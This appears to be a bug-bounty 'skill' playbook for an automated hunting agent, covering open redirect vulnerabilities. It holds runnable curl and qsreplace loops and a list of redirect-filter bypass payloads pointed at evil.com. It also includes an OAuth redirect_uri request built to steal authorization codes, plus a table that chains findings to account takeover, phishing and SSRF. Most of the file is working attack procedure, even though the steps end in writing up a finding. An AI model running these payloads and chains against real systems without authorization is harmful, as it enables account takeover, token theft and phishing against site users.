---
name: hunt-open-redirect
description: "Hunt Open Redirect — all types including low-impact, chained to OAuth token theft → ATO, phishing chains. URL parameter manipulation, JavaScript redirect, meta refresh, header injection. Use when hunting redirect bugs or building ATO chains."
sources: hackerone_public
report_count: 28
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "URL parameters: redirect, next, url, return, returnTo, continue, dest, destination, go, forward, location, target, redir, redirect_uri, callback, checkout_url, success_url, cancel_url"
  - "Path-based redirects: /logout?returnTo=, /login?next=, /sso?callback="
  - "JavaScript redirect sinks: location.*, window.open(), navigation APIs"
  - "DOM-based redirect sources: location.hash, location.search, URLSearchParams, document.referrer"
requires:
  - "target serves web applications with redirect functionality"
  - "target has authenticated flows for OAuth/SSO integration"
skip_if:
  - "target is API-only (no HTML redirects)"
  - "all redirect URLs are hardcoded and not parameter-controlled"
related_skills:
  hunt-oauth: "Open redirect chains to OAuth authorization code theft for ATO"
  hunt-phishing: "Open redirect enables brand spoofing attacks"
  hunt-ssrf: "Server-side redirect following enables SSRF escalation"

## GRAPH

### 1. IDENTIFY_REDIRECT_PARAM
type: probe
action: "Find all redirect-controlling parameters in target application"
run: |
  cat recon/$TARGET/urls.txt | gf redirect > recon/$TARGET/redirect-candidates.txt
  grep -E "(\?|&)(return|next|dest|go|forward|location|to|jump|target|out|link|logout)" recon/$TARGET/urls.txt >> recon/$TARGET/redirect-candidates.txt
pass: "Found redirect parameters in URL structure" → 2. TEST_BASIC_REDIRECT
fail: "No redirect parameters found" → 6. NOT_VULNERABLE
note: "Extract both common and uncommon redirect param names"

### 2. TEST_BASIC_REDIRECT
 type: detect
action: "Test basic redirect with collaborator payload"
run: |
  COLLAB="https://evil.com"
  cat recon/$TARGET/redirect-candidates.txt | qsreplace "$COLLAB" | while read url; do
    LOC=$(curl -s -I --max-redirs 0 "$url" | grep -i "^location:")
    [ -n "$LOC" ] && echo "BASIC: $url → $LOC"
  done
pass: "Location header points to collaborator domain" → 3. TEST_BYPASSES
fail: "No redirect or redirect stays on target" → 6. NOT_VULNERABLE
note: "Confirm server responds with 302/303/307/308"

### 3. TEST_BYPASSES
 type: probe
action: "Test common bypass techniques against redirect endpoint"
run: |
  BASE_URL="https://$TARGET/redirect?url="
  PAYLOADS=(
    "https://evil.com"
    "//evil.com"
    "/\\evil.com"
    "https://$TARGET@evil.com"
    "https://evil.com%23.$TARGET"
    "https://evil.com%09"
    "javascript:window.location='https://evil.com'"
  )
  for P in "${PAYLOADS[@]}"; do
    LOC=$(curl -s -I --max-redirs 0 "${BASE_URL}${P}" | grep -i "^location:")
    echo "BYPASS: $P → $LOC"
  done
pass: "At least one bypass succeeds" → 4. TEST_OAUTH_CHAIN
fail: "All bypasses fail, still vulnerable" → 5. WRITE_FINDING
note: "Protocol-relative, at-sign, and encoding bypasses common"

### 4. TEST_OAUTH_CHAIN
 type: probe
action: "Test OAuth authorization with malicious redirect_uri"
run: |
  OAUTH_URL="https://$TARGET/oauth/authorize"
  curl -sv "$OAUTH_URL?response_type=code&client_id=CLIENT_ID&redirect_uri=https://$TARGET/redirect%3Furl%3Dhttps%3A%2F%2Fevil.com" 2>&1 | grep -i "location:"
pass: "OAuth flow accepts malicious redirect_uri" → 5. WRITE_FINDING
fail: "OAuth validates redirect_uri strictly" → 5. WRITE_FINDING
note: "Chain to OAuth code theft = Critical severity"

### 5. WRITE_FINDING
 type: report
severity: "Medium"
title: "Open Redirect — {param} on {endpoint}"
evidence:
  - "Location header confirms redirect to collaborator domain"
  - "Bypass payload demonstrating vulnerability"
  - "Screenshot of redirect flow in browser"
note: "Severity: High/Critical if chained to OAuth auth code theft or ATO"

### 6. NOT_VULNERABLE
 type: report
severity: none
action: "No exploitable redirect found. Document parameters but no finding."

## VALIDATION

Before reporting, confirm ALL three:
1. The redirect endpoint accepts attacker-controlled URLs via parameter manipulation or DOM injection
2. Browser actually follows redirect to attacker-controlled domain (verified in real browser)
3. Session cookies survive cross-site redirect (victim's auth state transferred)

False positives:
- Redirects that validate/whitelist URLs strictly
- Redirects using SameSite=Strict cookies that block cross-site navigation
- OAuth flows with proper redirect_uri validation

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| Open redirect on OAuth authorize | hunt-oauth | Auth code theft → ATO (Critical) |
| Open redirect on login/next | hunt-ato | Silent account takeover via forced login |
| Any open redirect | hunt-phishing | Brand spoofing social engineering |
| Server-side redirect following | hunt-ssrf | Internal service enumeration/access |
| Logout redirect | hunt-session-fixation | Force password reset with known session |

## REFERENCES

- PortSwigger: DOM-based open redirection testing
- OWASP: Open Redirect Vulnerability Guide
- HackerOne: Open Redirect Bounty Guidelines